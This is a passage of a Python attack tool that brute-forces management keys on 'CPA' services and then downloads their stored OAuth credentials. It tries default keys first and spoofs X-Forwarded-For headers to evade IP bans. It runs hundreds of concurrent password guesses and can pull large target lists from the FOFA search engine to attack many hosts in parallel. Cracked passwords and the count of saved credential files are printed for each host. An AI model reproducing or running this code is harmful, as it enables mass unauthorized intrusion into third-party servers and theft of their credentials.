    print(f"[*] {summary_prefix}Trying default API keys on {target_str}...")
    found_default, default_key = try_default_api_keys(state, target_host, target_port)
    if found_default:
        print(f"[+] {summary_prefix}Default key found: '{default_key}'")
        print(f"[+] {summary_prefix}Downloading credentials...\n")
        saved_files = download_credentials(state, target_host, target_port, default_key, args.output)
        elapsed = time.time() - state.start_time
        print("=" * 60)
        print(f"  TARGET CRACKED (default key): {target_str}")
        print(f"  Password:    {default_key}")
        print(f"  Credentials: {len(saved_files)} files saved")
        print("=" * 60)
        print()
        return True, default_key, saved_files

    print(f"[-] {summary_prefix}No default keys found, proceeding with brute-force\n")

    # Trigger ban on ONE dedicated IP
    print(f"[*] {summary_prefix}Verifying X-Forwarded-For bypass on {target_str}...")
    for _ in range(6):
        try_password(state, target_host, target_port, "verify_ban_trigger")
    # Test bypass with a FRESH IP
    ok, code, _ = try_password(state, target_host, target_port, "verify_bypass")
    if code == 403:
        print(f"[-] {summary_prefix}XFF bypass not working on {target_str}, skipping")
        return False, None, []

    print(f"[+] {summary_prefix}XFF bypass confirmed\n")

    state.start_time = time.time()
    print(f"[*] {summary_prefix}Starting brute-force on {target_str} at {time.strftime('%H:%M:%S')}...")
    print()

    with ThreadPoolExecutor(max_workers=args.threads) as pool:
        futures = [
            pool.submit(worker, state, target_host, target_port, pwd)
            for pwd in passwords
        ]
        for future in futures:
            if state.found.is_set():
                pass
            try:
                future.result(timeout=30)
            except Exception:
                pass

    if state.found_password is None:
        elapsed = time.time() - state.start_time
        print(f"\n[-] {summary_prefix}Exhausted {len(passwords)} candidates on {target_str} in {elapsed:.1f}s")
        return False, None, []

    print(f"[+] {summary_prefix}Downloading credentials from {target_str} with key '{state.found_password}'...\n")
    saved_files = download_credentials(state, target_host, target_port, state.found_password, args.output)

    elapsed = time.time() - state.start_time
    print("=" * 60)
    print(f"  TARGET CRACKED: {target_str}")
    print(f"  Password:    {state.found_password}")
    print(f"  Attempts:    {state.attempts}")
    print(f"  Time:        {elapsed:.2f}s")
    print(f"  Rate:        {state.attempts / elapsed:.0f} attempts/sec")
    print(f"  Credentials: {len(saved_files)} files saved")
    print("=" * 60)
    print()

    return True, state.found_password, saved_files


def main():
    parser = argparse.ArgumentParser(
        description="CPA Management Key Brute-Force (High Concurrency + XFF Bypass)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  %(prog)s 127.0.0.1:8317                                        # Single target
  %(prog)s 127.0.0.1:8317 -t 500 -w passwords.txt                # 500 threads + custom dict
  %(prog)s --target-file targets.txt                              # Load targets from file
  %(prog)s --fofa --fofa-cookies "cookie_string"                  # FOFA with browser cookies
  %(prog)s --fofa --fofa-login-email user@example.com --fofa-login-password pass123  # Auto-login
  %(prog)s --fofa --fofa-cookies "cookies" --save-targets targets.txt --parallel-targets 5
  %(prog)s --download-only -k a1234 127.0.0.1:8317                # Just download credentials
        """,
    )

    parser.add_argument("target", nargs="?", help="Target host:port (not needed with --fofa or --target-file)")
    parser.add_argument("--target-file", help="File with targets (one host:port per line)")
    parser.add_argument("--save-targets", help="Save discovered targets to file")
    parser.add_argument("--parallel-targets", type=int, default=1, help="Number of targets to test in parallel (default: 1)")
    parser.add_argument("-w", "--wordlist", help="Custom wordlist file")
    parser.add_argument("-t", "--threads", type=int, default=100, help="Thread count (default: 100)")
    parser.add_argument("-o", "--output", default="./cpa_oauth", help="Output directory (default: ./cpa_oauth)")
    parser.add_argument("--tui", action="store_true", help="Include TUI password candidates (tui-{PID}-{nanosecond})")
    parser.add_argument("--download-only", action="store_true", help="Skip brute-force, just download")
    parser.add_argument("-k", "--key", help="Known management key for --download-only")

    fofa_group = parser.add_argument_group("FOFA Options")
    fofa_group.add_argument("--fofa", action="store_true", help="Enable FOFA search mode")
    fofa_group.add_argument("--fofa-key", help="FOFA API key")
    fofa_group.add_argument("--fofa-cookies", help="FOFA browser cookies (for web scraping)")
    fofa_group.add_argument("--fofa-login-email", help="FOFA email for auto-login")
    fofa_group.add_argument("--fofa-login-password", help="FOFA password for auto-login")
    fofa_group.add_argument("--fofa-cookies-file", default=".fofa_cookies",
                           help="File to save/load FOFA cookies (default: .fofa_cookies)")
    fofa_group.add_argument("--fofa-query", default=FOFA_DEFAULT_QUERY,
                           help=f"FOFA search query (default: '{FOFA_DEFAULT_QUERY}')")
    fofa_group.add_argument("--fofa-pages", type=int, default=1, help="Number of FOFA pages to fetch (default: 1)")

    args = parser.parse_args()

    has_fofa = args.fofa
    has_target = args.target is not None
    has_target_file = args.target_file is not None

    if not has_fofa and not has_target and not has_target_file:
        parser.error("Provide a target, --target-file, or use --fofa")

    if sum([has_fofa, has_target, has_target_file]) > 1:
        parser.error("Cannot use multiple target sources at the same time")

    if args.download_only and not args.key:
        parser.error("--download-only requires -k/--key")

    print("=" * 60)
    print("  CPA Brute-Force | XFF IP Ban Bypass | High Concurrency")
    print("=" * 60)
    print()

    passwords = build_passwords(args)
    print(f"[*] Total unique candidates: {len(passwords)}")
    print(f"[*] Threads: {args.threads}")
    print()

    targets = []
    if has_fofa:
        print(f"[*] Searching FOFA: {args.fofa_query}")

        fofa_cookies = args.fofa_cookies

        if args.fofa_login_email and args.fofa_login_password:
            print(f"[*] Auto-login mode: {args.fofa_login_email}")
            if os.path.exists(args.fofa_cookies_file):
                saved = fofa_load_cookies(args.fofa_cookies_file)
                if saved:
                    print(f"[+] Loaded saved cookies from {args.fofa_cookies_file}")
                    fofa_cookies = saved
            if not fofa_cookies:
                fofa_cookies = fofa_auto_login(
                    args.fofa_login_email,
                    args.fofa_login_password,
                    save_cookies=args.fofa_cookies_file,
                )
                if not fofa_cookies:
                    print("[-] FOFA login failed, exiting")
                    sys.exit(1)
        elif args.fofa_key:
            print(f"[*] Using FOFA API with key")
        elif fofa_cookies:
            print(f"[*] Using browser cookies")

        targets = fofa_search(args.fofa_query, api_key=args.fofa_key,
                            max_pages=args.fofa_pages, cookies=fofa_cookies)

        if not targets:
            print("[-] No targets found from FOFA, exiting")
            sys.exit(1)

        seen = set()
        unique_targets = []
        for t in targets:
            if t not in seen:
                seen.add(t)
                unique_targets.append(t)
        targets = unique_targets

        print(f"[+] Total unique targets from FOFA: {len(targets)}\n")

        # 保存目标到文件
        if args.save_targets:
            with open(args.save_targets, 'w') as f:
                for host, port in targets:
                    f.write(f"{host}:{port}\n")
            print(f"[+] Targets saved to {args.save_targets}\n")

    elif has_target_file:
        print(f"[*] Loading targets from {args.target_file}")
        with open(args.target_file) as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                if ":" in line:
                    host, port = line.rsplit(":", 1)
                    try:
                        port = int(port)
                        if 1 <= port <= 65535:
                            targets.append((host, port))
                    except ValueError:
                        continue
                else:
                    targets.append((line, 80))
        if not targets:
            print("[-] No valid targets in file, exiting")
            sys.exit(1)
        print(f"[+] Loaded {len(targets)} targets from file\n")
    else:
        if ":" in args.target:
            host, port = args.target.rsplit(":", 1)
            port = int(port)
        else:
            host = args.target
            port = 80
        targets = [(host, port)]

    if args.download_only:
        state = BruteForceState()
        for host, port in targets:
            target_str = f"{host}:{port}"
            print(f"[*] Downloading credentials from {target_str}...")
            download_credentials(state, host, port, args.key, args.output)
        return

    total_cracked = 0
    total_creds = 0
    results_summary = []
    results_lock = threading.Lock()

    def process_target(idx, host, port):
        nonlocal total_cracked, total_creds
        target_str = f"{host}:{port}"
        prefix = f"[{idx + 1}/{len(targets)}] " if len(targets) > 1 else ""

        print(f"\n{'#' * 60}")
        print(f"  TARGET: {target_str}")
        print(f"{'#' * 60}\n")

        found, password, saved_files = run_bruteforce(args, host, port, passwords, summary_prefix=prefix)

        if found:
            with results_lock:
                total_cracked += 1
                total_creds += len(saved_files)
                results_summary.append((target_str, password, len(saved_files)))

    if args.parallel_targets > 1 and len(targets) > 1:
        print(f"[*] Testing {len(targets)} targets with {args.parallel_targets} parallel workers\n")
        with ThreadPoolExecutor(max_workers=args.parallel_targets) as pool:
            futures = []
            for i, (host, port) in enumerate(targets):
                futures.append(pool.submit(process_target, i, host, port))
            for future in futures:
                try:
                    future.result()
                except Exception as e:
                    print(f"[-] Error: {e}")
    else:
        for i, (host, port) in enumerate(targets):
            process_target(i, host, port)

    print("\n" + "=" * 60)
    print("  BATCH COMPLETE")
    print(f"  Targets scanned: {len(targets)}")
    print(f"  Targets cracked: {total_cracked}")
    print(f"  Credentials:     {total_creds} files saved to {args.output}/")

    if results_summary:
        print(f"\n  {'Target':<30} {'Password':<20} {'Creds'}")
        print(f"  {'-' * 30} {'-' * 20} {'-' * 5}")
        for target_str, password, cred_count in results_summary:
            print(f"  {target_str:<30} {password:<20} {cred_count}")

    print("=" * 60)


if __name__ == "__main__":
    main()
